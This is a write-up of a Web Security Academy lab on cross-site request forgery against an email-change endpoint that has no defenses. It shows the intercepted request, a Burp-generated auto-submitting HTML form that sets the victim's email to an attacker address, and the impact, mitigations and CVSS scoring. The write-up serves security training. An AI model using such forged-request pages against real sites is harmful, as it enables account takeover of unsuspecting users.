# Title: CSRF Vulnerability with No Defenses

# **Description**

Cross-Site Request Forgery (CSRF) exploits the fact that browsers automatically attach cookies to every request made to a domain — including requests initiated by third-party pages. When a state-changing action (e.g., changing an email address) relies solely on a session cookie for authentication and includes no unpredictable token, any page can silently forge that request on behalf of a logged-in victim.

In this lab, the `/my-account/change-email` endpoint accepts a POST request with an `email` parameter. There is no CSRF token, no `SameSite` cookie attribute restricting cross-site delivery, and no `Origin`/`Referer` header validation. The server cannot distinguish a legitimate user-initiated request from one forged by a malicious third-party page.

When a logged-in victim visits the attacker's exploit page, the auto-submitting form fires the POST request to the target site. The victim's session cookie is attached automatically by the browser, the server processes it as legitimate, and the email address is changed without the victim's knowledge.

# **Steps to Exploit**

1. Log in with the provided credentials and intercept the **Change email** POST request in Burp Suite.
2. Confirm: no `csrf` parameter in the body, no `X-CSRF-Token` header, and no `SameSite=Strict/Lax` on the session cookie.
3. Use Burp Suite's **Generate CSRF PoC** (right-click → Engagement tools → Generate CSRF PoC) to produce the HTML form.
4. Host the generated HTML on the **Exploit Server** and deliver it to the victim.
5. When the victim's browser loads the page, the form auto-submits, changing their email address.

# **Proof of Concept**

**Intercepted change-email POST (no CSRF token present):**

```
POST /my-account/change-email HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=VICTIM_SESSION_COOKIE
Content-Type: application/x-www-form-urlencoded

email=original%40email.com
```

**Exploit HTML (hosted on attacker's Exploit Server):**

```html
<html>
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email"
          method="POST">
      <input type="hidden" name="email" value="pwned@evil.com" />
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```

The JavaScript fires `submit()` immediately on page load — no user interaction with the form is required. The browser attaches the victim's session cookie automatically.

**Screenshot – Intercepted POST request showing the absence of any CSRF token:**

![Change-email request with no CSRF token](<images/CSRF vulnerability with no defenses.png>)

# **Impact**

- Attacker can change the victim's email address, enabling password reset takeover and full account compromise.
- Any authenticated state-changing action on the site (password change, profile update, fund transfer) is equally exposed.
- No interaction beyond visiting a single URL is required from the victim.
- Particularly dangerous in combination with phishing campaigns or malicious ads.
- Affects all logged-in users simultaneously if the payload is embedded in a widely-visited page.

# **Mitigation / Remediation**

1. Implement **CSRF tokens**: generate a unique, unpredictable, per-session (or per-request) token and validate it server-side on every state-changing request.
2. Set the `SameSite=Strict` or `SameSite=Lax` attribute on session cookies to prevent them from being sent in cross-site requests.
3. Validate the `Origin` and `Referer` headers server-side to reject requests from unexpected origins.
4. Use the **Double Submit Cookie** pattern as a fallback where server-side token storage is impractical.
5. Require re-authentication (password confirmation) for sensitive actions such as email or password changes.

# **CVSS Score**

CVSS v3.1 Score: **6.5 (Medium)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploit is delivered via a URL; no physical access required |
| Attack Complexity | Low | No preconditions; any HTML page can host the forged form |
| Privileges Required | None | Attacker does not need an account on the target site |
| User Interaction | Required | Victim must visit the attacker's page while logged into the target site |
| Scope | Unchanged | Impact limited to the victim's account on the target application |
| Confidentiality | None | No data is read by the attacker directly |
| Integrity | High | Victim's account data (email) is modified without consent |
| Availability | None | No service disruption |
